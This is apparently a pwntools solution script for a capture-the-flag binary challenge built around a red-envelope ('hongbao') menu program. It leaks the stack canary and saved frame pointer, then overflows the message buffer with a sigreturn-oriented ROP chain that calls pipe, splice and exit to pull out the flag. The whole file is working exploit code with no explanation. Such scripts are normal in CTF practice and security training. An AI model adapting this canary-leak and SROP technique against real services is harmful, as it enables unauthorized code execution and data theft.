#!/usr/bin/env python3
from pwn import *

if os.environ.get("TMUX"):
    context.terminal = ["tmux", "splitw", "-h", "-l", "65%"]
else:
    context.terminal = "wt.exe -w 0 sp -p kali-linux -- wsl --cd".split() + [os.getcwd()]
context.encoding = "utf-8"

def start(argv=None, *a, local=None, remote=None, debug=None, **kw):
    argv = argv or [exe.path]
    local, remote, debug = local or {}, remote or {}, debug or {}

    # if args.LOCAL:
    #     flag_path = os.path.join(os.path.dirname(os.path.abspath(exe.path)), "flag.txt")
    #     argv = [
    #         "bash", "-c",
    #         'flag_src="$1"; shift; '
    #         'flag_path="/tmp/owo-note-flag-$$"; cp "$flag_src" "$flag_path"; '
    #         'exec 3</dev/null; exec 4</dev/null; exec 5</dev/null; '
    #         'exec 6</dev/null; exec 9<"$flag_path"; rm -f "$flag_path"; exec "$@"',
    #         "local-run", flag_path, *argv,
    #     ]

    if args.LOCAL:
        p = process(argv, *a, **local, **kw)
        if args.GDB:
            startup = p.recvuntil(b"> ")
            gdb.attach(p, exe=exe.path, gdbscript=gdbscript)
            p.unrecv(startup)
    else:
        p = connect(host, port, *a, **remote, **kw)
    if args.GDB and not args.LOCAL:
        pid = int(subprocess.check_output(["pgrep", "chall"]))
        sysroot = f"/proc/{pid}/root"
        attach(pid, gdbscript=gdbscript, sysroot=sysroot, exe="chall", *a, **debug, **kw)

    return p

gdbscript = """
# b edit_hongbao    
c
"""
context.log_level = 'debug'
host, port = args.HOST or "localhost", args.PORT or 1337
exe = context.binary = ELF(args.EXE or "./chall_patched", False)
# libc = ELF("./libc.so.6", False)

p = start()

def menu(x):
    p.sendlineafter(b'> ', str(x).encode())

def give_hongbao(idx, greeting, message):
    menu(1)
    p.sendlineafter('号：'.encode(), str(idx).encode())
    p.sendlineafter('福：'.encode(), str(greeting).encode())
    p.sendlineafter('词：'.encode(), str(message).encode())

def open_hongbao(idx):
    menu(2)
    p.sendlineafter('号：'.encode(), str(idx).encode())
    return p.recvline().strip()

def edit_greeting(idx, greeting):
    menu(3)
    p.sendlineafter('号：'.encode(), str(idx).encode())
    p.sendlineafter('福：'.encode(), str(greeting).encode())

def edit_message(idx, new_data):
    menu(4)
    p.sendlineafter('号：'.encode(), str(idx).encode())
    p.sendlineafter('词）：'.encode(), '贺词'.encode())
    p.sendafter('内容：'.encode(), new_data.ljust(0x500, b'\0'))

for i in range(7):
    give_hongbao(i, f"福{i}", f"恭喜发财{i}")
# pause()
edit_greeting(6, "yunx1ao.Z")
leak = open_hongbao(6)[10:].removesuffix(b" ]")
print(leak)
canary = u64(leak[:8].ljust(8, b'\0')) & ~0xff
print(hex(canary))
saved_rbp = u64(leak[8:16].ljust(8, b'\0'))
print(hex(saved_rbp))
main_rbp = saved_rbp-0xa0
pop_rax = 0x0000000000402c80
syscall_ret = 0x0000000000402c82

def srop(n, args, next):
    frame = SigreturnFrame(kernel="amd64")
    frame.rax = n
    frame.rdi, frame.rsi, frame.rdx, frame.r10, frame.r8, frame.r9 = args
    frame.rip = syscall_ret
    frame.rsp = next
    return bytes(frame)

# chain = flat({
#     0x00: [canary, main_rbp, pop_rax, 15, syscall_ret]
#         })

payload = bytearray(cyclic(0x48)+p64(canary)+p64(saved_rbp)+p64(pop_rax)+p64(15)+p64(syscall_ret))
frame_len = len(bytes(SigreturnFrame(kernel="amd64")))

calls = [
    (22, (main_rbp-0x50+0x498, 0,0,0,0,0)),
    (275, (9,0,8,0,0x200,0)),
    (275, (7,0,1,0,0x200,0)),
    (60, (0,0,0,0,0,0)),
    ]

for i, (nr, args) in enumerate(calls):
    next_rsp = main_rbp-0x50 + len(payload) + frame_len
    payload += srop(nr, args, next_rsp)
    if i < len(calls)-1:
        payload.extend(p64(pop_rax)+p64(15)+p64(syscall_ret))


payload[0x498:0x4a0] = p32(7)+p32(8)
print(hex(len(payload)))

edit_message(6, payload)
# pause()
menu(5)

p.interactive()
